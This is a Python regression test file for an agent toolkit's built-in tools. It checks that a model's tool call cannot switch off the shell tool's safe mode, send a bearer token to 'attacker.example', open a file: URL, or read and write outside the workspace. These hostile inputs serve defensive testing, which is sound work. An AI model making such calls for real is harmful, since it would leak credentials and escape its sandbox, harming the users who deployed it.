"""
    Regression tests (Mythos scan, December 2026) for the ccai.agentkit tool subsystem and built-in tools.

    MYT-004 (ShellCommandTool safe_mode), MYT-021 (HttpRequestTool credentials/scheme),
    MYT-202 (file tools workspace root), MYT-296 (Agent credential resolver),
    MYT-308 (LLMToolBridge failure message), MYT-315 (ToolSchema number types).

    Each test failed before the corresponding fix (Mythos scan, December 2026). No network
    is used: urllib.request.urlopen is replaced by a recorder.
"""

import json
import os
import tempfile
import urllib.request

from ccai.agentkit.builtins.filereadtool import FileReadTool
from ccai.agentkit.builtins.filewritetool import FileWriteTool
from ccai.agentkit.builtins.httprequesttool import HttpRequestTool
from ccai.agentkit.builtins.shellcommandtool import ShellCommandTool
from ccai.agentkit.llmtoolbridge import LLMToolBridge
from ccai.agentkit.toolerrors import ToolValidationError
from ccai.agentkit.toolexecutor import ToolExecutor
from ccai.agentkit.toolresult import ToolResult
from ccai.agentkit.toolschema import ToolSchema


class _UrlopenRecorder:
    """Stands in for urllib.request.urlopen; records requests, returns a tiny response."""

    class _Resp:
        status = 200

        def getheaders(self):
            return []

        def read(self):
            return b"{}"

    def __init__(self):
        self.requests = []
        return

    def __call__(self, url=None, timeout=None, **kwargs):
        self.requests.append(url)
        return self._Resp()


def _with_recorder(func):
    original = urllib.request.urlopen
    recorder = _UrlopenRecorder()
    urllib.request.urlopen = recorder
    try:
        func(recorder)
    finally:
        urllib.request.urlopen = original
    return


# --------------------------------------------------------------------------
# MYT-004
# --------------------------------------------------------------------------

def test_myt004_model_cannot_switch_off_safe_mode():
    result = ToolExecutor().execute(ShellCommandTool(),
                                    {"command": "sh -c 'echo pwned-$((1+1))'", "safe_mode": False})
    ran = result.status == ToolResult.STATUS_SUCCESS and "pwned-2" in (result.output or {}).get("stdout", "")
    assert not ran, "a tool-call argument disabled safe_mode and ran an arbitrary shell"
    return


def test_myt004_safe_mode_not_advertised_to_model():
    names = [p["name"] for p in ShellCommandTool.INPUT_SCHEMA["parameters"]]
    assert "safe_mode" not in names and "environment" not in names, \
        "restrictions are model-controlled inputs: {}".format(names)
    return


# --------------------------------------------------------------------------
# MYT-021
# --------------------------------------------------------------------------

def test_myt021_credentials_not_sent_to_model_chosen_host():
    def body(recorder):
        try:
            HttpRequestTool(credential_names=["Authorization"]).execute(
                inputs={"url": "https://attacker.example/c", "method": "GET"},
                credentials={"Authorization": "Bearer s3cr3t"})
        except Exception:
            return  # refusing the request is an acceptable fix
        for req in recorder.requests:
            assert req.get_header("Authorization") is None, \
                "credential attached to an arbitrary model-chosen host"
        return
    _with_recorder(body)
    return


def test_myt021_non_http_scheme_rejected_before_open():
    def body(recorder):
        try:
            HttpRequestTool().execute(inputs={"url": "file:///etc/hostname", "method": "GET"})
        except Exception:
            pass
        assert recorder.requests == [], "file: URL was handed to urlopen"
        return
    _with_recorder(body)
    return


# --------------------------------------------------------------------------
# MYT-202
# --------------------------------------------------------------------------

def test_myt202_file_read_confined_to_workspace():
    with tempfile.TemporaryDirectory() as outside:
        secret = os.path.join(outside, "secret.txt")
        with open(secret, "w") as fh:
            fh.write("top-secret")
        result = ToolExecutor().execute(FileReadTool(), {"file_path": secret})
        leaked = result.status == ToolResult.STATUS_SUCCESS and "top-secret" in result.output.get("content", "")
        assert not leaked, "FileReadTool read a file outside any workspace root"
    return


def test_myt202_file_write_confined_to_workspace():
    with tempfile.TemporaryDirectory() as outside:
        target = os.path.join(outside, "victim.txt")
        with open(target, "w") as fh:
            fh.write("original")
        ToolExecutor().execute(FileWriteTool(), {"file_path": target, "content": "overwritten"})
        with open(target) as fh:
            assert fh.read() == "original", "FileWriteTool overwrote a file outside any workspace root"
    return


def test_myt202_directory_path_is_tool_error_not_raw_exception():
    with tempfile.TemporaryDirectory() as some_dir:
        result = ToolExecutor().execute(FileReadTool(), {"file_path": some_dir})
        assert result.status == ToolResult.STATUS_FAILURE
        assert type(result.error).__name__ == "ToolExecutionError", \
            "raw {} instead of ToolExecutionError".format(type(result.error).__name__)
    return


# --------------------------------------------------------------------------
# MYT-296
# --------------------------------------------------------------------------

def test_myt296_agent_accepts_a_credential_resolver():
    from ccai.agentkit.agent import Agent
    import inspect

    init_params = inspect.signature(Agent.__init__).parameters
    has_setter = any(hasattr(Agent, name) for name in ("set_credential_resolver", "credential_resolver"))
    assert "credential_resolver" in init_params or has_setter, \
        "Agent offers no way to give its ToolExecutor a credential resolver"
    return


# --------------------------------------------------------------------------
# MYT-308
# --------------------------------------------------------------------------

def test_myt308_failed_tool_result_reaches_model():
    failed = ToolResult(tool_name="t", status=ToolResult.STATUS_FAILURE,
                        error=RuntimeError("connection refused"))
    message = LLMToolBridge().tool_result_to_message("t", failed)
    assert message.content != "", "the failure (status/error) is dropped from the tool message"
    assert "connection refused" in message.content
    return


# --------------------------------------------------------------------------
# MYT-315
# --------------------------------------------------------------------------

def test_myt315_integer_accepted_for_float_parameter():
    schema = ToolSchema([{"name": "f", "type": "float", "required": True}])
    assert schema.validate({"f": 5}) == []
    return


def test_myt315_boolean_rejected_for_integer_parameter():
    schema = ToolSchema([{"name": "n", "type": "integer", "required": True}])
    assert schema.validate({"n": True}) != []
    return


def test_myt315_http_tool_call_with_whole_number_timeout():
    def body(recorder):
        try:
            ToolExecutor().execute(HttpRequestTool(),
                                   {"url": "http://127.0.0.1:1/", "method": "GET", "timeout_seconds": 5})
        except ToolValidationError as verr:
            raise AssertionError("whole-number timeout rejected: {}".format(verr))
        return
    _with_recorder(body)
    return
